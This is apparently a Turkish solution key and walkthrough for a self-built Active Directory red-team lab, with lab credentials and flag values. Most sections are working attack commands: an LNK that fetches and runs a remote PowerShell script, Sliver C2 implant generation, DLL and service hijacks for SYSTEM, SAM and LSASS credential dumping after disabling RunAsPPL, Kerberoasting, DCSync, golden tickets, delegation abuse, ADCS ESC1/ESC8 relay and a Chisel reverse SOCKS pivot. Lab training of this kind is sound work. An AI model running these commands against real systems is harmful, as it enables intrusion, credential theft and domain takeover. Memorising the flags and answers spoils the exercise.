# Çözüm anahtarı ve walkthrough

Bu dosya labın çözümlerini ve flag değerlerini içeriyor. Önce senaryoyu kendin çözmeyi dene. Takıldığın adımda buraya bakıp snapshot'a dön, sonra aynı adımı tekrar kendin uygula.

Lab kurulumu ve doğrulamalar `04-advanced-lab-kurulumu.md` dosyasında. Son snapshot'lar: Kali `advanced-lab-v4`, WinServer25 `advanced-lab-v3`, Win11 `advanced-lab-v5`.

## Lab özeti

Ağlar:

- `NAT1` NAT Network `10.0.2.0/24`. Kali `.3`, WinServer25 `.4`, Win11 `.5`.
- `LAB-INT` internal network `10.10.0.0/24`. WinServer25 `.4`, Win11 `.5`. Kali'nin bu ağa rotası yok.

Makineler:

| VM | Hostname | NAT1 | LAB-INT | Rol |
|---|---|---|---|---|
| Kali | `kali` | `10.0.2.3` | yok | Saldırgan, C2, redirector, staging |
| WinServer25 | `WIN-AHEKOF54CB1.lab.local` | `10.0.2.4` | `10.10.0.4` | DC, DNS, ADCS, JEA, InternalMgmt |
| Win11 | `WIN11.lab.local` | `10.0.2.5` | `10.10.0.5` | İstemci, pivot, SRP |

Hesaplar:

| Hesap | Parola | Not |
|---|---|---|
| `LAB\Administrator` | `Password123!` | Domain Admin |
| `LAB\test.user` | `Password123!` | Başlangıç kullanıcısı |
| `LAB\sec.user` | `Password123!` | İkinci düşük yetkili kullanıcı |
| `WIN11\vboxuser` | `Vboxuser2026!` | Win11 yerel admin |
| `LAB\svc_sql` | `Summer2026!` | SPN `MSSQLSvc/WIN-AHEKOF54CB1.lab.local:1433`, DCSync |
| `LAB\svc_legacy` | `Legacy2026!` | AS-REP roastable |
| `LAB\helpdesk` | `Str0ng!Pass2026` | `test.user` üzerinde GenericAll; `svc_sql` ve `WIN11$` üzerinde yetkiler |
| `LAB\svc_web` | `Web2026!` | SPN `HTTP/portal.lab.local`, `HTTP/intranet.lab.local` |
| `LAB\svc_krb` | `Krb2026!` | SPN `HTTP/svc-krb.lab.local`, constrained delegation |
| `WS02$` | `Wsq2026!` | RBCD için saldırgan bilgisayar hesabı |

Flaglar:

| Flag | Yer | Gerekli erişim |
|---|---|---|
| `FLAG{foothold_test_user_1a2b}` | Win11 `C:\Users\Public\Documents\flags\flag1_foothold.txt` | `test.user` oturumu |
| `FLAG{local_system_via_win11_privesc_7c4e}` | Win11 `C:\Windows\System32\config\flag_system.txt` | SYSTEM veya Administrator |
| `FLAG{domain_admin_dcsync_3b9a}` | WinServer `C:\Users\Administrator\Desktop\flag_da.txt` | Domain Admin |
| `FLAG{internal_segment_pivot_5f2d}` | `http://10.10.0.4:8080/secret.txt` | Win11 üzerinden pivot |

## 1. Başlangıç ve enum

Win11'de `LAB\test.user` / `Password123!` oturumu aç. WinRM veya GuestControl da kullanabilirsin.

```powershell
whoami /all
hostname
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"Domain"
ipconfig /all
net user
net localgroup administrators
net localgroup "Remote Desktop Users"
Get-Service | Where-Object {$_.Status -eq 'Running'} | Select Name,DisplayName
Get-ScheduledTask | Where-Object {$_.TaskPath -notmatch 'Microsoft'} | Select TaskName,State
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Safer\CodeIdentifiers'
Get-MpComputerStatus | Select RealTimeProtectionEnabled,BehaviorMonitorEnabled,AntivirusEnabled
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' | Select RunAsPPL
Get-Content 'C:\Users\Public\Documents\flags\flag1_foothold.txt'
```

SRP tarafında `DefaultLevel=0`, `PolicyScope=0`, `TransparentEnabled=1`. Yani varsayılan Disallow, allowlist'te `%WINDIR%`, `%PROGRAMFILES%` ve `C:\Program Files (x86)` var.

Defender gerçek zamanlı koruma açık. LSA Protection için `RunAsPPL=2`.

Win11 iki NIC'li: `10.0.2.5` NAT1 tarafında, `10.10.0.5` LAB-INT tarafında.

## 2. Initial access

LabShare yolu `\\10.0.2.4\LabShare`. `test.user` Change, `sec.user` Read yetkisinde.

### HTA

`\\10.0.2.4\LabShare\Onboarding\Onboarding_Form.hta` zararsız bir marker çalıştırıyor. Çalışınca `C:\Users\Public\hta_executed.txt` dosyasına `HTA_OK` yazıyor.

```cmd
mshta \\10.0.2.4\LabShare\Onboarding\Onboarding_Form.hta
```

SRP veya Defender HTA'yı engelleyebilir. Tıklama testini kurulumda ayrıca denemedim. Engellenirse SRP bypass yolları devreye giriyor.

### LNK

`\\10.0.2.4\LabShare\Onboarding\Invoice_Q1_2027.lnk` şu komutu çalıştırıyor:

```powershell
powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "iwr -UseBasicParsing http://files.lab.local/lnk-test.ps1 | iex"
```

`files.lab.local/lnk-test.ps1` çalışınca `C:\Users\Public\lnk_executed.txt` yazılıyor. Gerçek saldırıda `lnk-test.ps1` yerine Sliver stager koyabilirsin.

### Sliver C2

Kali'de `sliver.service` aktif. HTTPS listener `127.0.0.1:8443`, domain `c2.lab.local`. Nginx 443 portunda SNI değerine bakıp `c2.lab.local` trafiğini buraya gönderiyor.

İmplant üretimi:

```text
[127.0.0.1] sliver > generate --http c2.lab.local:443 --os windows --arch amd64 --save /tmp/sliver_test.exe
```

Sliver v1.7.9'da eski `--https` parametresi yok, `--http` kullanılıyor. Derleme 3-4 dakika sürdü.

Win11'de çalıştırınca `implants` listesinde `TYPICAL_WORM` oturumu açıldı. Trafik `c2.lab.local:443` üzerinden Nginx'e, oradan 8443'e gitti. Örnek implant `/opt/crteamer/www/files/sliver_test.exe` dosyasında duruyor.

Listener'ı tekrar açmak gerekirse:

```bash
tmux new -s sliver-console
sliver --config ~/.sliver-client/configs/ybserin_127.0.0.1.cfg console
```

Console içinde:

```text
https --lhost 127.0.0.1 --lport 8443 --domain c2.lab.local
```

## 3. Win11 yetki yükseltme

Win11'de birbirinden bağımsız birkaç yol var.

### VulnDllTask

`C:\Program Files\VulnDll\app.exe` SYSTEM göreviyle 5 dakikada bir çalışıyor. Çalışma dizini `C:\ProgramData\VulnDll`. Uygulama `LoadLibrary("helper.dll")` çağırıyor. Bu dizin `test.user` tarafından yazılabiliyor.

Kendi DLL'ini derlemek istersen:

```bash
cat > helper.c <<'EOF'
#include <windows.h>
#include <string.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID x) {
    if (r == DLL_PROCESS_ATTACH) {
        HANDLE f = CreateFileA("C:\\Users\\Public\\dll_executed.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (f != INVALID_HANDLE_VALUE) { const char *m="DLL loaded\r\n"; DWORD w; WriteFile(f,m,(DWORD)strlen(m),&w,NULL); CloseHandle(f); }
    }
    return TRUE;
}
EOF
x86_64-w64-mingw32-gcc -shared -O2 -o helper.dll helper.c
```

Hazır örnek `/opt/crteamer/www/files/helper_test.dll` olarak duruyor. DLL'i `C:\ProgramData\VulnDll\helper.dll` yapıp görevi bekle. 5 dakika sürer. Administrator isen `Start-ScheduledTask VulnDllTask` ile hemen tetikleyebilirsin.

Doğrulamada `C:\Users\Public\dll_executed.txt` dosyasının sahibi `NT AUTHORITY\SYSTEM` çıktı.

Gerçek payload için DLL içine flag kopyalama kodu veya `WinExec("cmd /c net localgroup administrators LAB\\test.user /add", SW_HIDE)` koyabilirsin.

### VulnBackupTask

`C:\ProgramData\VulnTask\run.ps1` dosyasını `test.user` yazabiliyor. Görev SYSTEM olarak 5 dakikada bir çalışıyor. `marker.txt` ile çalıştığı doğrulandı.

`run.ps1` içeriğini şununla değiştir:

```powershell
Copy-Item 'C:\Windows\System32\config\flag_system.txt' 'C:\Users\Public\flag_system_out.txt' -Force
# veya:
# net localgroup administrators LAB\test.user /add
```

5 dakika bekle, sonra `flag_system_out.txt` dosyasını oku. Admin eklediysen yeni oturumda administrator olursun.

### VulnSvc

`C:\ProgramData\VulnSvc\svc.exe` dosyasını `test.user` değiştirebiliyor. Servis LocalSystem olarak çalışıyor, `DEMAND_START` ve servis DACL'inde Authenticated Users tam yetkili.

Payload exe'yi `svc.exe` üzerine yaz, sonra `sc start VulnSvc` çalıştır. Payload servis protokolü uygulamıyorsa SCM 1053 döndürür ama exe yine çalışır. Gerekirse `Start-Process sc.exe -ArgumentList 'start','VulnSvc'` kullan.

Örnek:

```bash
msfvenom -p windows/x64/exec CMD='cmd /c copy C:\Windows\System32\config\flag_system.txt C:\Users\Public\f.txt' -f exe -o svc.exe
```

Defender imza kontrolüne dikkat.

### VulnImpSvc

`C:\ProgramData\VulnImpSvc\svc.exe` dosyası `NT AUTHORITY\LocalService` olarak çalışıyor. `test.user` yazabiliyor, servis DACL'inde AU tam yetkili.

Payload servis olarak çalıştırıldı. `nt authority\local service` ve `SeImpersonatePrivilege Enabled` çıktısı alındı. LocalService'den SYSTEM'e geçmek için PrintSpoofer veya GodPotato gerekiyor. PrintSpoofer64 Defender imzasına takıldı ve exe bloklandı. Aracı değiştirmek, obfuscation uygulamak veya kendi SeImpersonate exploitini yazmak gerekiyor.

Örnek payload `svc_imp.exe`, kaynağı `advanced-setup/payloads/svc_imp.c`. LocalService altında `whoami` çalıştırıp PrintSpoofer deniyor.

### WeakConfigSvc

Servis LocalSystem, `DEMAND_START`, servis DACL'inde AU tam yetkili. Binary `C:\ProgramData\WeakSvc\svc.exe`.

`test.user` olarak beklenen akış:

```cmd
sc.exe config WeakConfigSvc binPath= "C:\Temp\payload.exe"
sc.exe start WeakConfigSvc
```

Bu yolu `test.user` ile uçtan uca çalıştırmadım. DACL'i `sc sdshow` ile kontrol ettim.

### VulnUnquoted

ImagePath `C:\VulnApp\legit svc.exe`, tırnak yok. `C:\VulnApp` dizinine `test.user` yazabiliyor. Servis LocalSystem, `DEMAND_START`, AU tam yetkili.

Beklenen akış: `C:\VulnApp\legit.exe` olarak payload bırak ve `sc start VulnUnquoted` çalıştır. Windows önce `legit.exe` dosyasını dener. Bu adımı uçtan uca denemedim; yapılandırma ve ACL doğru.

### flag_system

Yukarıdaki yollardan biriyle SYSTEM veya Administrator olduktan sonra:

```powershell
Get-Content 'C:\Windows\System32\config\flag_system.txt'
# FLAG{local_system_via_win11_privesc_7c4e}
```

## 4. Credential erişimi

### Registry hive dump

SYSTEM veya Administrator yetkisiyle:

```powershell
reg save HKLM\SAM C:\Temp\SAM /y
reg save HKLM\SYSTEM C:\Temp\SYSTEM /y
reg save HKLM\SECURITY C:\Temp\SECURITY /y
```

Dosyaları Kali'ye alıp:

```bash
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
# Yerel kullanıcı hashleri için: hashcat -m 1000 local_hashes.txt wordlist
# Cached domain cred varsa: hashcat -m 2100
```

### LSASS ve RunAsPPL

Win11'de `RunAsPPL=2`. `rundll32 comsvcs.dll MiniDump <lsass_pid>` erişimi engelledi.

Standart dump için geçici olarak:

```powershell
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
shutdown /r /t 0
```

Reboot sonrası:

```powershell
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <pid> C:\Temp\lsass.dmp full
```

Sonra Mimikatz ile `sekurlsa::minidump` kullanılabilir. PPL bypass ileri seviye konu; labda bu koruma gerçek bir engel olarak duruyor.

### DPAPI ve Credential Manager

`test.user` oturumunda:

```powershell
cmdkey /list
vaultcmd /listcreds:"Windows Credentials" /all
```

DPAPI pratiği için `cmdkey /generic:lab.local /user:LAB\svc_web /pass:Web2026!` ile kendi test credential'ını ekleyebilirsin.

## 5. AD enum ve yetki zinciri

LDAP signing zorunlu olduğu için basit `ldapsearch` bind hata verir: `Strong(er) authentication required`. `nxc`, impacket veya LDAPS kullan.

```bash
nxc smb 10.0.2.4 -u test.user -p 'Password123!' -d LAB --shares --users --groups
nxc ldap 10.0.2.4 -u test.user -p 'Password123!' -d LAB --bloodhound --collection All --dns-server 10.0.2.4
# veya:
bloodhound-python -u test.user -p 'Password123!' -d lab.local -ns 10.0.2.4 -c All
impacket-GetADUsers lab.local/test.user:'Password123!' -all -dc-ip 10.0.2.4
```

Win11'de `http://files.lab.local/SharpHound.exe` ve `PowerView.ps1` mevcut. SRP ve Defender engeline dikkat.

ACL zinciri:

- `test.user`, `helpdesk` üzerinde FULL CONTROL sahibi. Bu GenericAll demek.
- `helpdesk`, `svc_sql` üzerinde FULL CONTROL sahibi.
- `helpdesk`, `WIN11$` üzerinde GenericWrite sahibi. RBCD için kullanılıyor.
- `svc_sql`, domain üzerinde DCSync yetkilerine sahip: `Replicating Directory Changes` ve `Replicating Directory Changes All`.
- `svc_legacy` hesabında `DoesNotRequirePreAuth=True`.

Çözüm sırası:

1. `test.user` ile `helpdesk` parolasını sıfırla. `GenericAll` hakkı var. `Set-ADAccountPassword` veya PowerView `Set-DomainUserPassword` kullanılabilir.
2. `helpdesk` ile `svc_sql` parolasını sıfırla.
3. `svc_sql` ile DCSync yap.

## 6. Domain yetkisi ve DCSync

### Kerberoast ve DCSync

```bash
impacket-GetUserSPNs lab.local/test.user:'Password123!' -dc-ip 10.0.2.4 -request
# hashcat -m 13100 tgs.txt /opt/crteamer/wordlists/lab-passwords.txt --rules-file /usr/share/hashcat/rules/best64.rule
# svc_sql parolası: Summer2026!
```

DCSync:

```bash
impacket-secretsdump 'lab.local/svc_sql:Summer2026!@10.0.2.4' -just-dc-user Administrator
# DCSYNC_OK, 32 karakterlik NT hash döndü
```

Kali'den bu hash ile `wmiexec` denemesi timeout verdi. PTH veya lateral hareket için Win11 pivotunu ya da impacket-psexec, proxy üzerinden WinRM, golden ticket gibi başka bir yolu dene.

`krbtgt` hashini alırsan Golden Ticket üretebilirsin. Makine hesabı hash'i ile Silver Ticket pratiği de yapılabilir:

```bash
impacket-ticketer -nthash <krbtgt_ntlm> -domain-sid S-1-5-21-513249649-3106246966-4068200812 -domain lab.local Administrator
```

### AS-REP

```bash
impacket-GetNPUsers lab.local/svc_legacy -no-pass -dc-ip 10.0.2.4 -request
# hashcat -m 18200 asrep.txt /opt/crteamer/wordlists/lab-passwords.txt
# svc_legacy parolası: Legacy2026!
```

### Diğer SPN'ler

`svc_web` parolası `Web2026!`, `svc_krb` parolası `Krb2026!`.

### Constrained delegation

```bash
impacket-getST -spn cifs/WIN11.lab.local -impersonate Administrator -dc-ip 10.0.2.4 'lab.local/svc_krb:Krb2026!'
# Administrator@cifs_WIN11.lab.local@LAB.LOCAL.ccache
```

### RBCD

`WIN11$` üzerinde `msDS-AllowedToActOnBehalfOfOtherIdentity` değeri `WS02$` gösteriyor. Bunu kurulumda admin ile ayarladım. Pratikte `helpdesk` hesabının GenericWrite yetkisiyle yazılır.

`impacket-rbcd` LDAP signing nedeniyle çalışmadı. RSAT, PowerView veya LDAPS ile yazılabilir.

```bash
impacket-getST -spn cifs/WIN11.lab.local -impersonate Administrator -dc-ip 10.0.2.4 'lab.local/WS02$:Wsq2026!'
```

Sonuç Administrator ccache dosyası. Test ettim.

## 7. ADCS

### Keşif

```bash
certipy-ad find -u test.user@lab.local -p 'Password123!' -dc-ip 10.0.2.4 -ldap-scheme ldap -vulnerable -stdout
```

Varsayılan LDAPS bu ortamda SSL wrap hatası veriyor, `-ldap-scheme ldap` kullan. `User` şablonu ESC1 ve ESC15 olarak çıkıyor. `Domain Users` enroll edebiliyor. CA `LAB-CA`. Web Enrollment adresi `http://10.0.2.4/certsrv/`, 401 NTLM dönüyor.

### ESC1 sertifika talebi

```bash
certipy-ad req -u test.user@lab.local -p 'Password123!' -ca LAB-CA -template User \
  -upn administrator@lab.local \
  -sid S-1-5-21-513249649-3106246966-4068200812-500 \
  -dc-ip 10.0.2.4 -ldap-scheme ldap
# administrator.pfx oluşur
```

`-sid` vermeden alınan sertifika modern Windows SID eşleşmesi yüzünden PKINIT'te reddediliyor. `certipy auth -pfx administrator.pfx -dc-ip 10.0.2.4` TGT'yi aldı ama unPAC adımında `ciphertext integrity failure` verdi. Rubeus `asktgt /certificate:administrator.pfx` veya başka bir PKINIT aracı denenebilir.

### ESC8 notları

`/certsrv/` HTTP üzerinden NTLM kabul ediyor, `sslFlags=None` ayarı bilerek böyle. Relay için `ntlmrelayx.py` ve bir tetikleyici gerekiyor: `printerbug.py`, `PetitPotato`, `dfscoerce` gibi. Uçtan uca relay denemesini henüz yapmadım.

```bash
impacket-ntlmrelayx -t http://10.0.2.4/certsrv/certfnsh.asp -smb2support --adcs --template Machine
```

## 8. Lateral hareket ve pivot

Kali'den Win11'e 135, 445, 3389 ve 5985 açık.

```bash
nxc winrm 10.0.2.5 -u Administrator -p 'Password123!' -d LAB -x whoami
# Pwn3d!
```

Kali'den DC 5985 bloklu. Win11'den DC WinRM açık:

```powershell
Invoke-Command -ComputerName WIN-AHEKOF54CB1.lab.local -Credential (Get-Credential) -ScriptBlock { whoami }
```

Kali'den Win11'e `evil-winrm` ile girip pivot ve araç yükleyebilirsin.

Chisel SOCKS pivotu:

```bash
# Kali
chisel server --reverse --socks5 -p 8081

# Win11
chisel.exe client 10.0.2.3:8081 R:socks

# Kali
curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.4:8080/secret.txt
# FLAG{internal_segment_pivot_5f2d}
```

Kali'den doğrudan `curl http://10.10.0.4:8080/secret.txt` timeout verir.

DC üzerindeki `C:\Users\Administrator\Desktop\flag_da.txt` dosyasında `FLAG{domain_admin_dcsync_3b9a}` var. Administrator veya SYSTEM yetkisi gerekir.

## 9. JEA

DC'de `JEA-Helpdesk` endpoint'i var. `test.user` bağlanabiliyor, `Remove-ADUser` reddediliyor.

```powershell
$cred = New-Object PSCredential('LAB\test.user',(ConvertTo-SecureString 'Password123!' -AsPlainText -Force))
$s = New-PSSession -ComputerName WIN-AHEKOF54CB1.lab.local -ConfigurationName JEA-Helpdesk -Credential $cred
Invoke-Command -Session $s -ScriptBlock { Get-ADUser test.user | Format-List Name,SamAccountName,Enabled }
Invoke-Command -Session $s -ScriptBlock { Remove-ADUser test.user -Confirm:$false }   # reddedilir
```

Win11 Pro'da AppLocker yok, SRP ve JEA kullanılıyor. PowerShell ScriptBlockLogging ve transcription açık. Loglar `C:\PSLogs` altında.

## 10. Persistence ve yetki genişletme

Bu adımlar önceden kurulu değil. DA veya DCSync sonrası serbest pratik için:

- Golden ve Silver Ticket. `impacket-ticketer` veya Rubeus.
- AdminSDHolder, SDProp ve SID History. DSRestore veya Mimikatz.
- GPO ile startup script ya da scheduled task. WMI event subscription.
- DCShadow ve DCSync ile nesne değişiklikleri.
- ACL üzerinden kalıcılık. `helpdesk` ve `svc_krb` yolları zaten örnek.

## 11. Sık karşılaşılan sorunlar

1. Certipy varsayılan LDAPS denemesi çalışmıyor. `-ldap-scheme ldap` ekle.
2. `ldapsearch` basit bind yapamıyor, LDAP signing açık. `nxc`, impacket veya LDAPS kullan.
3. PrintSpoofer Defender tarafından engelleniyor. Aracı değiştir veya başka bir SeImpersonate exploit dene.
4. LSASS dump `RunAsPPL=2` yüzünden engelleniyor. `RunAsPPL=0` ve reboot ya da PPL bypass gerekiyor.
5. WinRM boot sonrası bazen geç kalkabilir. Son ayarlarda `AUTO_START` yaptım, `VulnSvc` ve `VulnUnquoted` `DEMAND_START`. Sorun olursa `Start-Service WinRM` çalıştır.
6. Kali'den DC'ye `wmiexec` PTH denemesi timeout veriyor. Win11 pivotu veya başka araç kullan.
7. Sliver v1.7.9'da `--http` kullan. Derleme 3-4 dakika sürebilir.
8. Chisel: Kali'de `chisel server --reverse --socks5 -p 8081`, Win11'de `chisel.exe client 10.0.2.3:8081 R:socks`. SOCKS portu Kali'de `127.0.0.1:1080`.
9. HTA dosyası host'ta antivirüs tarafından silinebilir. LabShare içindeki kopya güvende.

## 12. 5 saatlik çalışma sırası

1. `test.user` ile Win11'de foothold, ardından flag1.
2. Enum ve Win11 privesc. `VulnDllTask` veya `VulnBackupTask` ile SYSTEM, sonra flag_system.
3. SAM, SECURITY ve SYSTEM dump. Cached credential veya Win11'deki DA oturumu ya da DPAPI.
4. Kerberoast ile `svc_sql`, crack ve DCSync. `svc_legacy` için AS-REP. `svc_web` ve `svc_krb` da var.
5. `svc_krb` constrained delegation ile Win11. RBCD'de `WS02$` ile Win11.
6. ADCS ESC1 isteği. İsteğe bağlı ESC8 relay.
7. Win11 pivot ve Chisel SOCKS ile iç segmentteki flag.
8. DC üzerinde flag_da.
9. Persistence ve temizlik notları.
